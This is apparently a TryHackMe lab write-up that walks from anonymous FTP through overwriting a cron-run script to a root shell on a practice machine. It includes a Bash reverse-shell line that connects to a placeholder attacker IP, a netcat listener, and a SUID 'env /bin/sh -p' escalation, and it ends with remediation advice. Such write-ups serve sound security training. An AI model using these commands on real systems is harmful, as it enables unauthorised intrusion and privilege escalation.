# TryHackMe — Anonymous

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **OS** | Linux (Ubuntu) |
| **Date** | 2026-12-02 |
| **Skills** | Anonymous FTP, writable cron script, Bash reverse shell, SUID `env` |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

1. Anonymous FTP exposes a world-writable `scripts` folder with a cleanup script, `clean.sh`, that a cron job runs every few minutes as the user **namelessone**.
2. Replacing `clean.sh` with a Bash reverse shell gives a shell as namelessone.
3. `/usr/bin/env` has the SUID bit. `env /bin/sh -p` gives a shell with root's effective UID: **root**.

No credentials were needed at any point.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

```
PORT      STATE    SERVICE
21/tcp    open     ftp
22/tcp    open     ssh
139/tcp   open     netbios-ssn
445/tcp   open     microsoft-ds
555/tcp   filtered dsf
...                              (23 more filtered high ports)
```

nmap also printed `giving up on port because retransmission cap hit`. The scan rate was high enough to lose packets, and the scattered `filtered` ports are noise from that, not services. I left them out of the version scan.

```bash
nmap -p 21,22,139,445 -sV -sC -oN serveis.txt <TARGET>
```

```
21/tcp  open  ftp         vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts [NSE: writeable]
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 4.7.6-Ubuntu (workgroup: WORKGROUP)
```

The `ftp-anon` script already shows the key detail: anonymous login works, and the `scripts` folder is writable by everyone. I started there.

SMB (139/445) also accepts the guest account, but I didn't enumerate it: the FTP path led to a shell first.

## 2. Anonymous FTP

```
$ ftp <TARGET>
220 NamelessOne's FTP Server!
Name: anonymous
230 Login successful.
ftp> cd scripts
ftp> ls -la
drwxrwxrwx    2 111      113          4096 Jun 04  2020 .
drwxr-xr-x    3 65534    65534        4096 May 13  2020 ..
-rwxr-xrwx    1 1000     1000          314 Jun 04  2020 clean.sh
-rw-rw-r--    1 1000     1000         1247 Dec 02 16:53 removed_files.log
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt
```

On a directory, `w` means anyone can create, delete or replace files inside it. On `clean.sh` itself, the last triad (`rwx`, "others") means anyone can overwrite it.

```
$ cat to_do.txt
I really need to disable the anonymous login...it's really not safe
```

```bash
#!/bin/bash
# clean.sh

tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

The script does nothing useful. `tmp_files` is a variable set to `0`, not a list of files. The test is also broken: `[ $tmp_files=0 ]` has no spaces around `=`, so it checks whether the string `0=0` is non-empty, which is always true. Every run appends the same "nothing to delete" line to the log.

**Who runs it, and how often?** The log had about 30 identical lines and had been modified that same day. Listing the folder again six minutes later, the log had grown by about 20% without me touching anything. Something runs the script automatically every few minutes: a **cron job**. The files belong to UID 1000, the first regular user on the system, so that is the likely account.

## 3. Foothold — namelessone (writable cron script)

A script that I can overwrite, run on a schedule by another user, means my code runs as that user. I replaced `clean.sh` with a Bash reverse shell:

```bash
#!/bin/bash

bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
```

The shebang makes the cron job run it with `bash`, which understands `/dev/tcp`, so no `bash -c` wrapper is needed.

```bash
nc -lvnp 4444          # listener first, the cron job can fire at any moment
```

```
ftp> cd scripts
ftp> put clean.sh
ftp> ls -la
-rwxr-xrwx    1 1000     1000           60 Dec 02 17:10 clean.sh
```

Overwriting the file kept its permissions, so it stayed executable. A few minutes later:

```
listening on [any] 4444 ...
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET>] 35606
namelessone@anonymous:~$ whoami
namelessone
namelessone@anonymous:~$ id
uid=1000(namelessone) gid=1000(namelessone) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
namelessone@anonymous:~$ cat user.txt
<redacted>
```

**Dead end:** my first thought was the PHP reverse shell that ships with Kali (pentestmonkey). That one needs a web server to execute it. Here the file is run by cron through `#!/bin/bash`, so the payload has to be a Bash command.

## 4. Privilege escalation — SUID `env`

```
namelessone@anonymous:~$ sudo -l
sudo: no tty present and no askpass program specified
```

sudo wants namelessone's password, which I didn't have, so a better TTY wouldn't help. Next, SUID binaries:

```bash
find / -perm -4000 2>/dev/null
```

```
/bin/umount
/bin/fusermount
/bin/ping
/bin/mount
/bin/su
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/bin/passwd
/usr/bin/env
/usr/bin/gpasswd
...
/usr/bin/sudo
/usr/bin/at
/usr/bin/pkexec
```

(plus the usual copies under `/snap/core/...`)

Everything is standard Ubuntu except **`/usr/bin/env`**. `env` can run any other program (`env program`), so with the SUID bit that program starts with root's effective UID. GTFOBins → env → SUID:

```
namelessone@anonymous:~$ env /bin/sh -p
whoami
root
id
uid=1000(namelessone) gid=1000(namelessone) euid=0(root) groups=1000(namelessone),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd)
cat /root/root.txt
<redacted>
```

The `id` output shows why `-p` matters. SUID changes the **effective** UID (`euid=0`) but not the real one (`uid=1000`). When `sh` or `bash` start with different real and effective UIDs, they drop the privileges back to the real user. `-p` (privileged mode) turns that protection off.

**Not tried:** namelessone is in the `lxd` group, which is a known route to root on its own (mounting the host filesystem inside a privileged container). The SUID `env` was quicker.

**Dead end:** after the user flag, I opened a `pics` folder in namelessone's home with two images and started looking at them for steganography. I was already that user, so the images could at best give me a hint or this same user's password. I went back to the escalation checklist (`sudo -l` → SUID) instead.

## Attack chain

```
nmap → 21 (anonymous FTP, writable scripts/)
     → clean.sh (writable by everyone) + removed_files.log growing on its own = cron job
     → overwrite clean.sh with a Bash reverse shell → namelessone
     → find SUID → /usr/bin/env → env /bin/sh -p → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Anonymous FTP login enabled (the admin's own `to_do.txt` says so) | Disable it (`anonymous_enable=NO` in `vsftpd.conf`) |
| FTP folder writable by anonymous users | Make the anonymous area read-only, or remove it |
| A script run by cron is writable by everyone and lives in a folder exposed over FTP | Keep scheduled scripts in a directory only their owner can write to (`chmod 755`, owned by that user or root), never in a shared or served folder |
| SUID bit on `/usr/bin/env` | Remove it (`chmod u-s /usr/bin/env`); general-purpose tools that run other programs must never be SUID |
| User in the `lxd` group | Treat `lxd` membership as root-equivalent; only grant it to admins |

## Lessons learned

- **`ftp-anon` with `[NSE: writeable]` is the first thing to check.** It takes two minutes.
- **A log that grows on its own means something runs on a schedule.** Compare the size and time of a file twice, a few minutes apart, when you can't read the crontab.
- **Ask two questions about any script: who runs it, and what can I read or write that it touches?** Here the answer to the second was the script itself.
- **Choose the payload by what executes it.** PHP reverse shell for a web server, a Bash one-liner for a cron script.
- **Stick to the privilege escalation checklist** before spending time on files that can't raise privileges.
- **`-p` keeps the SUID privileges in `sh`/`bash`.** Without it the shell drops back to the real user.
- **Noisy `filtered` ports plus `retransmission cap hit` mean the scan rate was too high**, not a firewall.
